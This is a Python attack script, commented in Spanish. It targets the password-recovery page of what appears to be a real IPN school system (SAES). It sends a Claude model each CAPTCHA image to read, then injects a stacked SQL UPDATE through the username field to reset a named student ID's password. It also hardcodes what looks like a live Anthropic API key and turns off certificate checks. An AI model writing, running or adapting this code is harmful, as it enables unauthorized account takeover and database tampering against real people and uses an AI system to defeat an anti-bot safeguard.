import requests
import time
import re
import base64
import anthropic
from anthropic.types import TextBlock
from bs4 import BeautifulSoup, Tag
from typing import Literal
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ================= CONFIGURACIÓN =================
ANTHROPIC_API_KEY = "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"  # ¡PEGA TU API KEY!
URL = "https://www.saes.cecyt9.ipn.mx/SendEmail/RecuperaPass.aspx"

TARGET_USER = "2025090388"
NEW_PASSWORD = "pito"
# =================================================

client = anthropic.Anthropic(api_key=ANTHROPIC_API_KEY)

MediaType = Literal["image/jpeg", "image/png", "image/gif", "image/webp"]


def detect_media_type(data: bytes) -> MediaType:
    if data.startswith(b"\xff\xd8\xff"):
        return "image/jpeg"
    if data.startswith(b"\x89PNG\r\n\x1a\n"):
        return "image/png"
    if data.startswith(b"GIF87a") or data.startswith(b"GIF89a"):
        return "image/gif"
    if data.startswith(b"RIFF") and data[8:12] == b"WEBP":
        return "image/webp"
    return "image/jpeg"


def get_captcha_claude(session, soup):
    vcid_input = soup.find(
        "input",
        {"id": "LBD_VCID_c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha"},
    )
    if not isinstance(vcid_input, Tag):
        return None, None

    vcid = vcid_input.get("value")
    if not vcid:
        return None, None

    img_url = f"https://www.saes.cecyt9.ipn.mx/BotDetectCaptcha.ashx?get=image&c=c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha&t={vcid}"
    img_res = session.get(img_url)

    img_bytes = img_res.content
    media_type = detect_media_type(img_bytes)
    img_base64 = base64.b64encode(img_bytes).decode("utf-8")

    prompt = "Extract exactly the 3 or 4 alphanumeric characters from this CAPTCHA image. Return ONLY the characters, no extra text, no spaces."

    try:
        response = client.messages.create(
            # MODELO ACTUALIZADO: claude-sonnet-4-6 (o claude-haiku-4-5-20251001)
            model="claude-sonnet-4-6",
            max_tokens=10,
            messages=[
                {
                    "role": "user",
                    "content": [
                        {
                            "type": "image",
                            "source": {
                                "type": "base64",
                                "media_type": media_type,
                                "data": img_base64,
                            },
                        },
                        {"type": "text", "text": prompt},
                    ],
                }
            ],
        )

        text_block = next(
            (block for block in response.content if isinstance(block, TextBlock)), None
        )

        if not text_block:
            return vcid, None

        captcha_text = text_block.text.strip()
        captcha_text = re.sub(r"[^a-zA-Z0-9]", "", captcha_text)

        if len(captcha_text) >= 3:
            return vcid, captcha_text
        else:
            return vcid, None

    except anthropic.APIError as e:
        print(f"[-] Error de API Anthropic: {e}")
        time.sleep(2)
        return vcid, None
    except Exception:
        return vcid, None


def execute_update():
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"})

    print("[*] Iniciando ataque de Stacked Queries con Claude API...")
    print(f"[*] Objetivo: Cambiar contraseña de '{TARGET_USER}' a '{NEW_PASSWORD}'")

    while True:
        try:
            res = session.get(URL, verify=False, timeout=10)
            soup = BeautifulSoup(res.text, "html.parser")

            vs_input = soup.find("input", {"id": "__VIEWSTATE"})
            ev_input = soup.find("input", {"id": "__EVENTVALIDATION"})

            if not isinstance(vs_input, Tag) or not isinstance(ev_input, Tag):
                print("[-] No se encontraron los tokens de la página. Reintentando...")
                time.sleep(2)
                continue

            viewstate = vs_input.get("value")
            eventvalidation = ev_input.get("value")

            if not viewstate or not eventvalidation:
                continue

            vcid, captcha_text = get_captcha_claude(session, soup)
            if not captcha_text:
                print("[-] Falló el captcha, reintentando...")
                continue

            print(f"[*] Claude leyó el captcha: {captcha_text}")

            payload = (
                f"{TARGET_USER}'; "
                f"UPDATE Usuarios SET Password = '{NEW_PASSWORD}' WHERE Usuario = '{TARGET_USER}'; "
                f"SELECT TOP 1 'a' AS E_MAIL_PERSONAL, 'a' AS NOMBRE FROM Usuarios;--"
            )

            data = {
                "__EVENTTARGET": "",
                "__EVENTARGUMENT": "",
                "__VIEWSTATE": viewstate,
                "__VIEWSTATEGENERATOR": "B6DB4BEE",
                "__EVENTVALIDATION": eventvalidation,
                "ctl00$mainCopy$Txt_usuario": payload,
                "ctl00$mainCopy$CaptchaCodeTextBox_Recupera": captcha_text,
                "LBD_VCID_c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha": vcid,
                "LBD_BackWorkaround_c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha": "0",
                "ctl00$mainCopy$sndmail": "Enviar Correo",
            }

            start_time = time.time()
            res = session.post(URL, data=data, verify=False, timeout=15)
            elapsed = time.time() - start_time

            print(f"[*] Respuesta HTTP: {res.status_code} (Tiempo: {elapsed:.2f}s)")

            if "Correo enviado correctamente" in res.text:
                print("\n[+] ¡ÉXITO! El UPDATE se ejecutó sin errores.")
                print(
                    f"[+] Ahora intenta iniciar sesión con el usuario '{TARGET_USER}' y la contraseña '{NEW_PASSWORD}'."
                )
                break
            elif "Captcha incorrecto" in res.text:
                print("[-] Captcha incorrecto. Reintentando...")
                continue
            elif res.status_code == 500:
                print("\n[-] Error 500: El WAF bloqueó el payload o la consulta falló.")
                break
            else:
                print("[-] Respuesta inesperada.")
                break

        except requests.exceptions.RequestException as e:
            print(f"[-] Error de red: {e}")
            time.sleep(3)
            continue


if __name__ == "__main__":
    execute_update()
